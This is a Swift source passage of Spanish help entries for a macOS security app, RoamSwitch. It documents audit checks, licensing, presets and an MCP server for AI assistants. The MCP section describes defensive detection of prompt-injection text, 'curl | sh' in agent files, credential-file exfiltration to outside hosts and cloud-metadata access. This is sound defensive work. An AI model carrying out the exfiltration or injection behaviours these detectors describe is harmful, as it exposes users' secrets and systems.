pudo comprobar». Sin paquetes de Homebrew y sin PHP, el elemento no aplica y no cuenta en la puntuación. Sin datos también indica «No se pudo comprobar». No se ve el software distinto de PHP que no se instaló con Homebrew, las vulnerabilidades sin fila en los datos ni las CVE añadidas a KEV después de la última lista KEV (la línea de detalle muestra la versión de los datos y la fecha de KEV). Los archivos de sesión de PHP los lee el análisis de detección de web shells, no este elemento. La línea de estado indica cuántos de los paquetes instalados figuran en los datos.
                • 24. Exposición a través de Tailscale (`overlay_exposure`, defensa de red): comprueba qué puede ver el tailnet de este Mac cuando está en un tailnet. Con el bloqueo de entrada de Tailscale (shields up) desactivado, falla si un puerto de riesgo (SSH, compartir archivos, control remoto, una base de datos, un servidor de inferencia de IA sin autenticación y similares) escucha donde el tailnet puede alcanzarlo. Solo cuentan los listeners enlazados a un comodín o a una dirección del tailnet (100.64.0.0/10, fd7a:115c:a1e0::/48); uno solo en la dirección de la LAN o en loopback no cuenta. También falla si ngrok o cloudflared funciona junto a Tailscale (se juzga por el nombre del ejecutable). Anunciar un nodo de salida o rutas de subred, y Tailscale SSH, se muestran como estado y nunca hacen fallar la comprobación. Lee `tailscale status --json` (solo si está en marcha), `tailscale debug prefs` (solo ShieldsUp, AdvertiseRoutes y RunSSH; el resto se descarta y no se registra ninguna clave), la lista de puertos en escucha y los nombres de los programas en ejecución. No se envía nada al exterior ni se cambia ningún ajuste. Si no se encuentra Tailscale o no está en marcha, el punto no aplica y no cuenta en la puntuación. Cuando un puerto de riesgo es alcanzable y el bloqueo de entrada está desactivado, también lee `tailscale debug netmap` (solo el PacketFilter, las reglas ACL que recibió este dispositivo, y el número de pares, los dispositivos que ve este Mac, que solo se cuentan sin leer su contenido; las claves de esa salida se descartan y no se registra nada). Un puerto que esas reglas limitan a dispositivos concretos se muestra como "N orígenes" y no se señala; un puerto que ninguna regla permite tampoco se señala. Pero si el número de orígenes alcanza casi todos los dispositivos que ve este Mac (al menos 5 dispositivos, 90 % o más), el puerto se considera sin restricción, se señala y se muestra como «accesible desde casi toda la tailnet». Esto nunca significa que la ACL sea correcta. Si las reglas no se pueden leer con certeza (el comando no está permitido o falla, la salida no es el JSON esperado, una regla usa comodín, rango o capacidades), el veredicto queda como sin ACL y el puerto se sigue señalando. El cortafuegos de macOS no se acepta como motivo para aprobar. Para bloquear las conexiones entrantes, ejecute `sudo tailscale set --shields-up` (las conexiones de este Mac hacia otros dispositivos siguen funcionando).
                • 25. Exposición de SNMP (`snmp_exposure`, exposición de puertos): lee la configuración del servicio SNMP (snmpd) que incluye macOS. En /etc/snmp/snmpd.conf y en los archivos *.conf de snmpd.conf.d y snmpd.d, falla si una línea conserva el nombre de comunidad SNMP por defecto y no limita ni el origen ni el OID (rocommunity, rwcommunity, o un com2sec cuyo origen es default). Si snmpd está escuchando (UDP 161 en una dirección que no es de bucle local), avisa de que otros dispositivos pueden leer su información ahora; si está detenido, de que podrían hacerlo en cuanto se active. La configuración original pasa porque está limitada a un solo OID, y snmpd se entrega desactivado. Un servicio que escucha con una configuración sana (solo SNMPv3, por ejemplo) no es un fallo. Solo se leen los archivos de configuración y la salida de `netstat -an -p udp`; no se inicia snmpd y no se envía nada a la red. Los nombres de comunidad nunca se muestran ni se registran. Las líneas include de snmpd.conf no se siguen.
                • 26. Identificación de redes de confianza (enlace registrado) (`trusted_network_identity`, defensa de red): comprueba si la red registrada a la que está conectado el Mac se registró junto con el tipo de enlace (Open, WPA2, etc.). Un registro antiguo sin esa anotación se considera de confianza solo por la MAC de la puerta de enlace; una red falsa con la misma MAC y un cifrado más débil pasaría inadvertida, por lo que falla. Si el Mac no está en una red registrada, no aplica y no entra en la puntuación. Elige «Volver a registrar en la red actual para anotar el enlace» en «Redes registradas» del menú para corregirlo (el nombre y el nivel de protección no cambian). Solo se leen la lista de registros del equipo y la MAC de la puerta de enlace ya conocida; no se envía nada a la red.
                • 27. Datos de Alpine para el análisis de imágenes de contenedor (`container_image_map`, endurecimiento del sistema): comprueba si están instalados los datos firmados de Alpine con los que la herramienta MCP `run_container_image_scan` compara una imagen Alpine. La app los instala una vez por semana. Mientras no estén instalados, una imagen Alpine recibe «no comprobado» (`no_map`), que no debe leerse como «no se encontró nada». No aplica, y queda fuera de la puntuación, cuando docker no está instalado. Solo se lee un archivo local, no se envía nada a la red y no se ejecuta ningún análisis de imágenes.
                • Notas: 100 = S, 85-99 = A, 70-84 = B, por debajo de 70 = C. También disponible mediante la herramienta MCP `get_security_report`.
                • Puntuación y ajustes preestablecidos: la puntuación se calcula tomando como ideal el ajuste «Seguridad máxima». Una protección que los ajustes preestablecidos activan o desactivan cuenta como superada si está activada y como no superada si está desactivada. Una protección que ya comprueba otro punto no se cuenta dos veces. Las protecciones que requieren Pro, o cuyos requisitos no se cumplen, no son aplicables. El punto «Diferencia con el ajuste preestablecido» (`preset_gap`) no entra en la puntuación; enumera la diferencia entre el ajuste elegido y «Seguridad máxima». Una puntuación más baja con un ajuste más ligero es el comportamiento correcto.
                • Estado de las protecciones: una ventana que muestra, protección por protección (36), si cada protección activada funciona de verdad. Se abre desde el menú (Auditoría de seguridad Mac > 🛡️ Estado de las protecciones…) o con «Mostrar todas las protecciones…» en la tarjeta al principio del informe de diagnóstico (un resumen y solo las protecciones que no funcionan). Hay cinco estados: Funciona, Funciona en parte, No funciona, Desactivado y Solo Pro. Una protección que no funciona muestra su código de motivo (por ejemplo `pro_not_active`, `helper_not_connected`, `system_extension_not_approved`) y una frase con la causa y la solución; según el motivo, hay también un botón: «Activar Pro…», «Aprobar el asistente…» o «Abrir Ajustes del Sistema…». Se vuelve a leer cada 15 segundos y con «Comprobar de nuevo». Una función Pro que solo está activada por defecto en un Mac sin Pro aparece como «Solo Pro» y no cuenta como fallo. Mientras una protección no funciona, la parte superior del menú muestra también una línea «⚠️ Hay protecciones que no funcionan (N). Ver el motivo…». El veredicto sale de los mismos datos que las marcas del menú, las notificaciones y la herramienta MCP `get_guard_status`. Cuando se detiene la actualización de los datos de detección (`state_stale`), no se envía notificación; solo aparece en el menú y en esta ventana. Cada fila indica qué vigila la protección (su propósito) y dónde está en el menú. Una fila que no funciona muestra además la causa, el efecto en la detección, la situación (qué entrada se detuvo, el número y la hora de los reinicios, los nombres de los archivos que no se pudieron leer y por qué), pasos numerados y los botones disponibles (abrir los ajustes de Acceso total al disco, reiniciar esta protección, abrir esta función, etc.). La descripción emergente del menú y la notificación empiezan con las mismas frases (nombre, propósito, entrada, causa, efecto). Los readers de `get_guard_status` incluyen ejemplos de lo que el último análisis no pudo leer (skippedSamples: ruta y motivo, hasta 5).
                • Aviso de ajuste debilitado (activado por defecto): tras un diagnóstico, un ajuste que estaba bien la vez anterior (o no aplicaba) y ahora falla se comunica en una sola notificación. Cubre 10 ajustes que no cambian por sí solos (SSH, sudo, SIP, Gatekeeper, actualizaciones automáticas, XProtect, protección antiphishing del navegador, protección de la conexión de accesorios, FileVault, antigüedad de la copia de seguridad). Lo que depende del momento (Wi-Fi, ARP, puertos expuestos) queda fuera, igual que los elementos del cortafuegos, cuyo resultado depende de la red conectada. Una comprobación que no se pudo medir no cuenta. El primer diagnóstico solo registra, el mismo punto no se repite en 24 horas, y un debilitamiento ocurrido mientras el aviso estaba desactivado no se comunica al reactivarlo. No se envía nada. Desactívelo con «Avisar si se debilita un ajuste» en el menú; su estado es configRegressionNotice en `get_guard_status`. La edición Linux tiene la misma función (la hace el demonio tras su auditoría horaria, sin distinción Pro).
                • Avisos de que la protección se detuvo o se debilitó (un guardián detenido, el ayudante o la extensión Endpoint Security detenidos, el estado de la protección ilegible, un interruptor de servicios compartidos que falló, un nodo de salida de Tailscale sin conexión o con la ruta sin proteger): se envían a Free igual que a Pro (banner e historial de avisos). El mismo texto no se repite en 10 minutos, y una ventana de mantenimiento los silencia, como en Pro. Los avisos de detección no cambian.
                • Auditoría de permisos de extensiones del navegador (elemento de menú «🧩 Revisar los permisos de las extensiones del navegador…»): lee el manifest.json de las extensiones de los navegadores de la familia Chromium y las clasifica por la combinación de permisos. debugger es alto; el acceso a todos los sitios junto con webRequest, cookies, tabs o scripting es medio; nativeMessaging, proxy, management y un permiso fuerte que solo se pide más tarde son informativos. Una extensión cargada en modo desarrollador, o que se actualiza desde un sitio que no es una tienda, recibe una nota en lugar de un nivel. Respecto al estado que marcó como revisado, una extensión nueva o un permiso ampliado se avisa automáticamente (la notificación es Pro; solo un aviso, no se detiene nada). No se envía nada por la red y la lista se queda en este Mac. Firefox no se lee.
                """,
                recommendation: "Abre el informe de auditoría con regularidad, resuelve los puntos marcados con ⚠️ siguiendo los pasos de corrección, y mantén al menos la nota A."
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "Patrulla autónoma en segundo plano, actualización de definiciones ClamAV y análisis programados",
                summary: "Cada 4 horas, actualiza en segundo plano la auditoría de seguridad, los puertos, los dispositivos USB y el estado de XProtect (todas las ediciones). Pro además avisa de caídas de puntuación, actualiza automáticamente las definiciones de ClamAV, y ejecuta un análisis antivirus diario.",
                details: """
                • Auditoría periódica (todas las ediciones): unos 30 segundos después del inicio y después cada 4 horas, para que los resultados se mantengan actualizados aunque permanezcas horas en la misma red.
                • Aviso de caída de puntuación (Pro): notifica cuando la puntuación cae por debajo de 80 o fallan 4 puntos o más.
                • Definiciones de ClamAV (Pro): ejecuta `freshclam` en silencio.
                • Análisis programado (Pro): una vez al día, analiza `~/Downloads`, `~/Desktop` y `~/Library/LaunchAgents` con ClamAV. Las amenazas se ponen en cuarentena automáticamente con una alerta urgente; un resultado limpio genera solo un aviso discreto de finalización. Si solo se encuentra la firma de prueba EICAR, no se muestra nada, y solo se registra en el historial de notificaciones.
                """,
                recommendation: "En Pro, instala ClamAV para que las actualizaciones de definiciones y los análisis programados se ejecuten automáticamente."
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "Herramientas de simulación (autoprueba)",
                summary: "Comprueba con seguridad que la defensa contra ransomware, el Air-Gap de detección de malware y la detección de riesgos de Docker funcionan, sin ningún ataque real ni daño a archivos.",
                details: """
                • Ubicación: en la parte inferior de «Protección contra malware (XProtect y ClamAV)».
                • 🚨 Simulación de defensa contra ransomware (Modo prueba)…: ejecuta los mismos pasos que un intento de cifrado detectado para comprobar el Air-Gap y la ventana de emergencia. No se daña ningún archivo.
                • 🚨 Simulación de Air-Gap por detección de malware (prueba)…: ejecuta los mismos pasos que una detección real de XProtect para comprobar la contención y la ventana de emergencia. El evento se etiqueta como simulación.
                • ⚠️ Simulación de detección de riesgos de Docker (Modo prueba)…: comprueba que llega la notificación de contenedor privilegiado. Docker no se toca.
                • Nota: las pruebas de Air-Gap sí cortan la red temporalmente de verdad. Libérala desde la ventana de emergencia (las simulaciones cuentan como confianza alta, así que no se liberan solas a los 10 minutos; tras hasta 1 hora pasan al modo degradado).
                • Para probar la protección de descargas puedes usar un archivo de prueba EICAR inofensivo (sin aviso; se registra en el historial de notificaciones).
                """,
                recommendation: "Ejecuta una simulación una vez tras activar Pro o cambiar ajustes para confirmar que las notificaciones y el Air-Gap se comportan como se espera."
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "Herramienta asistente con privilegios (RoamSwitchHelper, XPC)",
                summary: "Solo las operaciones que necesitan permisos de root (cortafuegos PF, servicios compartidos, DNS, Air-Gap, etc.) las realiza un asistente LaunchDaemon con privilegios separados, mediante XPC.",
                details: """
                • Separación de privilegios: la app principal se ejecuta con permisos de usuario normales y solo delega en `RoamSwitchHelper` los cambios de reglas pf, el control de demonios de compartición, los ajustes DNS, la fijación ARP, el hash de archivos críticos y tareas similares.
                • Registro: se registra mediante el SMAppService de macOS como un LaunchDaemon incluido en la app. El primer uso requiere aprobación en Ajustes del Sistema → General → Elementos de inicio y extensiones. No puede registrarse si la app no está en la carpeta Aplicaciones (faq_install_location).
                • Demonios acompañantes: también se registran los LaunchDaemons asistentes para la red de seguridad del Air-Gap (liberación automática tras 10 minutos con confianza baja, modo degradado tras el límite con confianza alta) y la puerta de arranque (hasta 90 segundos).
                • Verificación: las firmas de código (Team ID) se comprueban en las conexiones XPC, rechazando llamadas de procesos no autorizados.
                • Nueva aprobación tras una actualización: la app intenta cambiar automáticamente al nuevo asistente, pero macOS puede dejarlo pendiente de aprobación de todos modos. En ese caso, el icono de la barra de menús cambia a un aviso y muestra «⚠️ Se requiere nueva aprobación tras la actualización», además de enviarse una notificación.
                • Guardado de archivos de estado: los archivos de estado que guardan el asistente y la app se escriben en un archivo temporal de la misma carpeta, se vuelcan al disco y luego se renombran a su sitio. Un destino que es un enlace simbólico no se escribe. Un archivo que actualizan varios procesos, como la app y el servidor MCP, se bloquea antes de leerlo y escribirlo. Un JSON en el que una clave aparece dos veces se trata como dañado, nunca como un registro vacío.
                """,
                recommendation: "Aprueba el asistente cuando se te solicite en el primer inicio. Si no está aprobado, el menú muestra «⚠️ Aprobar el asistente…». Si este aviso o notificación aparece tras una actualización, los mismos pasos (Ajustes del Sistema > General > Ítems de inicio y extensiones) permiten volver a aprobarlo."
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "Integración del servidor MCP (acceso para asistentes de IA)",
                summary: "RoamSwitch.app incluye un servidor MCP (Model Context Protocol), para que asistentes de IA como Claude puedan preguntar por el estado de seguridad de tu Mac. Ninguna herramienta cambia ajustes, niveles de protección, puertos ni dispositivos. Solo tres herramientas escriben algo, y únicamente en sus propios archivos de registro.",
                details: """
                • Transporte: solo stdio local. Binario: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`.
                • Herramientas principales (43 en total): `get_security_report` (auditoría de seguridad), `verify_security_findings` (vuelve a comprobar si los hallazgos de la auditoría siguen presentes; solo lectura; `change` distingue una corrección de una comprobación que nunca se aplicó), `get_exposed_ports`, `get_guard_status`, `audit_url_safety`, `audit_secrets`, `audit_mcp_configs` (revisa los archivos de configuración de clientes MCP en busca de entradas de riesgo, incluido un servidor que lee textos escritos por otras personas junto a otro que puede ejecutar comandos o enviar datos al exterior (la configuración que necesita la inyección de prompt indirecta); local, solo lectura; también se abre en una ventana propia desde Protección contra malware → «🧩 Auditar la config. MCP (integraciones de IA)…»), `audit_agent_setup` (revisa los archivos de instrucciones, skills y ajustes de OpenClaw dados a agentes de IA en busca de contenido de riesgo, como caracteres Unicode invisibles, instrucciones anuladas, curl | sh y la forma de una fuga de secretos; con las mismas reglas revisa también la memoria de los agentes y, en los proyectos registrados, `.vscode/tasks.json` (tareas que se ejecutan al abrir la carpeta) y `.github/workflows` (código de pull requests ejecutado con secretos, texto no confiable insertado en scripts, acciones de terceros no fijadas a un commit); en la configuración de Claude Code (`settings.json` y `settings.local.json` en `~/.claude` y en la carpeta `.claude` de cada proyecto registrado) comprueba además un modo de permisos que ejecuta todo sin preguntar, una regla de permiso que admite cualquier comando, hooks y un endpoint de API cambiado, e indica la configuración que se ha vuelto más permisiva desde que el estado se marcó como revisado (una regla de denegación eliminada, una regla de permiso amplia o un hook añadidos, el modo de permisos elevado, el sandbox desactivado); el texto de reglas y comandos nunca se devuelve; local, solo lectura; también se abre como ventana desde Protección contra malware → «🤖 Auditar archivos de instrucciones de agentes de IA…»), `audit_security_logs`, `get_quarantine_status`, `get_notification_history`, `get_canary_status`, `get_port_anomaly_incidents`, `get_ssh_guard_incidents` (registros de fuerza bruta SSH e inicios de sesión SSH recientes; solo lectura), `get_runtime_threat_status`, `get_incident_timeline` (cronología de incidentes de contención),`run_container_image_scan`(compara los paquetes de una imagen local de Alpine, Debian o Ubuntu, leída con docker save, con el mapa de CVE de su propia distribución y versión; las demás distribuciones y versiones se indican como no cubiertas; no se ejecuta nada dentro de la imagen; solo lectura),`run_container_version_check`(comprueba la versión upstream de cada contenedor en ejecución, NGINX_VERSION en nginx, con los avisos publicados por el proyecto; solo se lee la salida de docker y se descartan las demás variables de entorno; solo lectura),`get_detection_coverage` (enumera las técnicas de ataque que RoamSwitch puede y no puede detectar; solo lectura), `get_network_history` (aprendizaje del historial de red), `get_system_timeline` (registro diario de los puertos a la escucha, los paquetes de Homebrew y los hashes de los principales archivos de configuración, y de lo que cambió; solo lectura), `get_privilege_escalation_paths` (ejecuta el PathScope instalado con sus permisos y devuelve cómo una cuenta podría llegar a root; solo lectura), `get_access_log_report` (ejecuta el AccessScope instalado con sus permisos y devuelve los ataques hallados en los registros web, SSH y de autenticación legibles; solo lectura), `get_link_guard_status` (modo de Link Guard, dónde se aplica, listas de permitidos y de bloqueo adicional y bloqueos de los últimos 7 días; solo lectura), `get_vpn_status` (los ajustes de la VPN en redes no fiables; el estado real del túnel no se ve aquí), `verify_fim` (vuelve a calcular el hash de los archivos críticos del sistema legibles y lo compara con la línea base guardada; solo lectura), `run_package_cve_scan`, `run_package_cve_scan_languages`, `run_active_vuln_scan` (sondas no destructivas solo hacia 127.0.0.1), `run_npm_audit_signatures` (contacta con el registro de npm; Pro, opcional), y `get_app_help` (esta base de conocimiento).
                • Registro de ejecución de procesos (Pro, solo lectura): `search_exec_events` (buscar eventos de inicio) y `get_process_tree` (ancestros y descendientes de un proceso).
                • Recursos: 4 documentos (`roamswitch://docs/features`, `roamswitch://docs/alerts-and-messages`, `roamswitch://docs/settings-guide`, `roamswitch://docs/troubleshooting`), 5 habilidades (`roamswitch://skills/<nombre>`: procedimientos paso a paso para que un agente de IA juzgue las alertas de anomalía de puertos, los resultados del análisis activo y de CVE de paquetes, el ransomware y la cronología de incidentes, y cierre los hallazgos) y 31 fichas de amenazas (`roamswitch://threat-briefs/<actor>`: referencias sobre actores estatales, con las funciones de RoamSwitch que corresponden). 40 recursos en total.
                • Más herramientas de solo lectura: `get_ransomware_entropy_guard_status` (alertas de cifrado masivo por entropía, y los programas y carpetas que excluyó de esa protección), `get_browser_credential_watch_status` (lecturas de los almacenes de contraseñas y cookies de los navegadores por otros programas, y los avisos que detuvo), `get_sensor_audit_results` (resultados de auditorías recogidos de un RoamSwitch Sensor emparejado; nunca solicita una auditoría), `get_vulnerability_scan_history` (cuándo se ejecutó por última vez cada sonda del análisis activo, en qué puerto, y el resultado).
                • Comprobaciones de red de audit_url_safety: de forma predeterminada, `audit_url_safety` analiza solo en este Mac y no envía nada (`networkChecks` es `disabled`). Si activa «Permitir que las herramientas de IA (MCP audit_url_safety) comprueben también los destinos de redirección y el DNS del correo» en la ventana de comprobación de enlaces (Protección contra malware → «🔗 Comprobar un enlace manualmente…»; desactivado de forma predeterminada), hace con el enlace que entrega una IA lo que hace esa ventana: solicitudes HEAD a lo largo de las redirecciones (como máximo 5 saltos, 3 segundos para conectar y 3 para transferir, sin cuerpo de la página, sin cookies ni Referer, sin proxy), la fecha de inicio del certificado TLS y consultas MX, SPF y DMARC para una dirección de correo. Nunca se conecta a direcciones de loopback, privadas, link-local, CGNAT, unique-local ni de metadatos de la nube (una redirección a una de ellas detiene el seguimiento y `redirectBlockedReason` indica el motivo), y permite 10 comprobaciones por minuto, URL de hasta 2048 caracteres y 30 segundos por llamada. Como la IA elige la dirección, la propia URL puede llegar al host que nombra: actívelo solo si lo acepta.
                • Procesos en pausa y listas detenidas: `get_canary_status` también lista los procesos que el asistente mantiene en pausa tras una detección (`pausedProcesses`: pid, nombre, ruta, cuándo se pausó, por qué y cómo liberarlo). Esa lista es solo de root, así que responde la aplicación RoamSwitch en ejecución (Pro); si no responde, `available` es false y una lista vacía no significa que no haya nada en pausa. `get_guard_status` (la entrada `ransomwareEntropyGuard`) y `get_ransomware_entropy_guard_status` muestran los programas y carpetas que excluyó de la protección contra ransomware (`userExcludedFolders`), y `get_guard_status` los avisos que detuvo para el tráfico periódico y el acceso a credenciales del navegador (`userExclusions`). Todo es de solo lectura: se cambia en la aplicación con la contraseña de administrador, nunca por MCP. Una lista que no se pudo leer lo indica (`unreadable`, `userExclusionsUnreadable`, `userExcludedFoldersUnreadable` en true), lo que no es lo mismo que una lista vacía.
                • Registro de llamadas: cada `tools/call` queda en `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl` (modo 0600, las 2000 llamadas más recientes): la hora, el nombre de la herramienta, los nombres de los argumentos (nunca sus valores), cómo terminó la llamada y cuánto tardó. Una llamada que nunca terminó queda como `started`. Nada de esto se envía a ningún sitio.
                • Idioma: las respuestas siguen el ajuste de idioma de la app. `get_app_help` acepta un argumento `language` (ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT).
                • Herramientas que escriben estado local: `run_active_vuln_scan` (añade sus resultados al historial local de análisis), `audit_security_logs` (actualiza la referencia de patrones de registro y el historial de notificaciones, salvo mientras la auditoría periódica de registros está en marcha) y `run_npm_audit_signatures` (npm escribe su propia caché y sus registros) escriben estado local, por lo que su indicación MCP de solo lectura es falsa. Ninguna cambia un ajuste ni el nivel de protección.
                • audit_mcp_configs: También señala, en el env de un servidor MCP, las variables que hacen pasar su tráfico por un proxy (HTTP_PROXY, HTTPS_PROXY, ALL_PROXY), le hacen confiar en una autoridad de certificación adicional (NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO) o desactivan la comprobación de certificados (NODE_TLS_REJECT_UNAUTHORIZED=0) (traffic_interception_env, gravedad medium). Los valores nunca se muestran, y de un proxy solo se muestra el host. Puede ser un ajuste correcto de un proxy de empresa; el mensaje lo indica.
                • Seguridad: ninguna herramienta cambia un ajuste ni el nivel de protección, así que ni siquiera una IA manipulada mediante inyección de instrucciones puede cambiar el nivel de protección ni aislar puertos.
                • La detección de textos con forma de instrucción cubre ahora también las peticiones de listar las herramientas o de revelar claves de API, tokens o variables de entorno (system-prompt-leak), las peticiones de confirmar o responder que se tiene autoridad (authority-claim) y las órdenes de informar de que algo es seguro, de que no hay amenaza o de que está resuelto (instruction-override). El número de categorías no cambia.
                • Detección de cambios en la configuración de agentes de IA: un aviso en segundo plano que compara con el estado que aceptó al pulsar «Marcar como revisado». Es solo para Pro y no se ejecuta mientras no haya un estado aceptado. Su estado se muestra en la ventana de auditoría y como agentSetupWatch en `get_guard_status` (motivo no_baseline o pro_not_active); mientras no haya un estado aceptado, la ventana de auditoría dice que empieza al pulsar el botón. Una notificación nombra los archivos y lo que cambió (añadido, definición de servidor MCP modificada, ajuste más permisivo), y el mismo cambio no se repite. Desactívela con «Avisar automáticamente de cambios en la configuración de agentes de IA (Pro)» en el menú (activada por defecto). El estado aceptado está en la cuenta de este Mac, así que un agente que se ejecuta como el mismo usuario puede cambiarlo. No se envía nada. La edición Linux tiene la misma función (la hace el demonio, sin distinción Pro).
                • Nuevos hallazgos de audit_mcp_configs: un servidor https en otro host cuya configuración no lleva credenciales (remote_no_auth, medium; no hay problema si el cliente inicia sesión con OAuth al conectar) y un servidor lanzado para escuchar en todas las interfaces (`--host 0.0.0.0` y similares; mcp_wide_bind, high).
                • SARIF: `audit_mcp_configs`, `audit_agent_setup`, `run_active_vuln_scan`, `run_package_cve_scan`, `run_package_cve_scan_languages` también devuelven SARIF 2.1.0 con `format: "sarif"`.
                • get_system_timeline: devuelve las instantáneas diarias que guarda la app (hasta 90 días) de los sockets a la escucha, los paquetes de Homebrew y los hashes de los principales archivos de configuración, y los cambios entre ellas. `since` admite `yyyy-MM-dd` o `7d`. El contenido de los archivos nunca se guarda ni se devuelve. Es el equivalente de `roamswitch timeline --since` de la edición Linux.
                • Comprobación previa a la ejecución para agentes de programación con IA (agent-check): si se llama a `RoamSwitchMCPServer agent-check` desde un hook PreToolUse de Claude Code, examina el destino antes de que se ejecute una herramienta. Una dirección de metadatos de la nube (169.254.169.254 y similares) da deny; una llamada que contiene a la vez un archivo de credenciales (.ssh, .aws, .env, etc.) y un destino fuera de la red de este Mac da ask. Las direcciones de bucle local y privadas, y las llamadas sin nada que comunicar, no imprimen nada y terminan con el código 0, de modo que la confirmación de permisos del propio agente funciona como antes. `--print-hook-config` solo muestra un ejemplo para pegar y no cambia ningún ajuste. Es una ayuda para la detección, no un muro: no se ve el contenido de un archivo de script, las variables, la sustitución de comandos, los comandos divididos ni el base64, los nombres no se resuelven y nunca se conecta a la red. El registro (`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`) guarda solo el nombre de la herramienta y la clave del motivo, nunca los valores.
                """,
                recommendation: "Para la configuración, consulta faq_mcp_setup. Puedes preguntar en lenguaje natural, como «¿Está mi Mac seguro ahora mismo?» o «¿Qué significa esta notificación?»"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Licencia Pro de por vida (compra única, hasta 2 Mac)",
                summary: "Pro es una licencia de por vida de compra única (2980 ¥ / 19,99 $) utilizable en hasta 2 Mac. El token de licencia firmado con Ed25519 se verifica en el dispositivo, así que Pro sigue funcionando sin conexión tras activarse.",
                details: """
                • Funciones de Pro: las defensas automáticas marcadas con (Pro) en el menú (detección de ransomware mediante archivos señuelo, corte vinculado a XProtect, bloqueo automático de puerto desconocido y aislamiento de servidor de desarrollo, bloqueo automático de suplantación ARP, fijación ARP/NDP de la puerta de enlace, túnel VPN, protecciones BadUSB y de almacenamiento USB, Protección web y correo, Protección contra amenazas DNS, Protección de enlaces, desactivación automática de Bluetooth, defensa ClickFix, vigilancia de registros de inicio automático, detección de riesgos de Docker, supervisión de manipulación de archivos críticos, auditoría periódica de registros), notificaciones de amenazas en tiempo real, avisos de patrulla y análisis programados, exportación CSV de registros, y más.
                • Tipos de licencia: Pro de por vida (2 Mac) y Team de por vida (5 Mac).
                • Activación: introduce tu clave de licencia (ROAM-XXXX-…) desde «💎 Activar / Comprar Pro…». El token firmado emitido por el servidor se verifica con la clave pública incluida en la app y se guarda en el llavero.
                • Desactivación: desde la ventana de licencia. Elimina la licencia de este Mac y libera la plaza en el servidor (la desactivación local siempre ocurre aunque falle la solicitud de red).
                • Al caducar: las protecciones exclusivas de Pro se desactivan automáticamente, y se liberan el túnel VPN y el aislamiento de puertos.
                """,
                recommendation: "Considera Pro si quieres contención automática, defensa en tiempo real y avisos de patrulla. Al cambiar de Mac, desactívala primero en el antiguo antes de activarla en el nuevo."
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "Preajustes de configuración (Ligero, Equilibrado, Seguridad estándar, Seguridad máxima)",
                summary: "«Preajuste de configuración», en la parte superior del menú, cambia a la vez las defensas automáticas y algunos intervalos. Es una función Pro. Justo después de activar Pro, el preajuste es «Equilibrado», y «Seguridad estándar» se ofrece una sola vez.",
                details: """
                • Los cuatro preajustes: «Ligero» reduce al mínimo el consumo de recursos permanente y mantiene las detecciones básicas. «Equilibrado» equilibra el consumo de recursos y la seguridad, y es casi igual al valor de fábrica (la única diferencia es que el recorrido de los archivos de inicio de la carpeta personal se hace cada 300 segundos en lugar de cada 60). «Seguridad estándar» es el preajuste habitual sin tener en cuenta los recursos: añade el registro de ejecución de procesos, el registro de procesos que abren archivos, el aislamiento automático de ClickFix y intervalos de comprobación cortos. «Seguridad máxima» activa todas las protecciones configurables, incluidas las que aumentan los falsos positivos, detienen su trabajo o envían datos al exterior.
                • Versión gratuita: el menú muestra «Preajuste de configuración (Pro)…», que abre la ventana de licencia. No se cambia nada.
                • Mac recién configurado: justo después de activar Pro, el preajuste es «Equilibrado». Un Mac que ya tiene Pro conserva sus valores al actualizar (el menú muestra «Ajustes predeterminados»).
                • Justo después de activar Pro se ofrece una sola vez «Seguridad estándar» («Aplicar seguridad estándar» o «Mantener Equilibrado»). La lista de cambios es la que muestra la confirmación del preajuste. «Seguridad máxima» no se ofrece: solo se aplica si la elige en el menú. No se vuelve a ofrecer tras quitar y volver a poner la licencia, ni tras caducar y renovarse.
                • Antes de escribir nada, una sola confirmación enumera lo que cambia. No aparecen las confirmaciones de cada protección. La de «Seguridad máxima» enumera, una línea por elemento, todo lo que aumenta los falsos positivos, detiene el trabajo, envía datos al exterior o aísla la red.
                • Deshacer: «Deshacer la aplicación…» en el submenú restablece los valores anteriores a la última aplicación (un solo nivel, no la anterior).
                • En cuanto cambie a mano un solo ajuste, el menú muestra «Personalizado».
                • Lo que un preajuste no cambia: la configuración de confianza de red (redes registradas, nivel de protección fuera de casa, ajustes manuales), las listas de permitidos, las carpetas vigiladas, los umbrales de SSH, la VPN, el emparejamiento del Sensor y el reenvío de eventos. Los permisos como el acceso total al disco no se pueden conceder desde un preajuste; lo que falta se enumera después de aplicarlo.
                • No se aplica nada durante un aislamiento Air-Gap. Levántelo antes con «Levantar aislamiento Air-Gap» en el menú.
                • MCP: `preset` en `get_guard_status` lee el preajuste actual (`selected`, `matches`, `lockedByLicense`, `differsFromSelected`). MCP no puede cambiarlo.
                """,
                recommendation: "Elija «Ligero» para ahorrar recursos, «Equilibrado» para el uso diario y «Seguridad estándar» para una detección más densa. Con «Seguridad máxima», lea la confirmación línea por línea antes de elegirla."
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsEsNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ Alerta de suplantación ARP (MITM)",
                summary: "Aparece cuando hay indicios de que un dispositivo de tu red se hace pasar por el router (puerta de enlace) para espiar o manipular tu tráfico.",
                details: """
                • Causa: un atacante envía respuestas ARP falsificadas para que tu tráfico pase por él (ataque de intermediario). Se detecta cuando la IP de la puerta de enlace se mantiene igual pero su dirección MAC cambia de repente. Un reinicio de router o un cambio de Wi-Fi en malla también pueden causarlo.
                • Defensa automática: en Bloqueo máximo con «Bloqueo automático al detectar suplantación ARP (suplantación de red) (Pro)» activado, contención Air-Gap inmediata. En otros niveles, solo notificación, y el menú muestra «Suplantación ARP detectada: cortar toda la red ahora».
                """,
                recommendation: """
                1. Deja de introducir contraseñas, hacer pagos o transmitir tráfico de trabajo en esta red de inmediato.
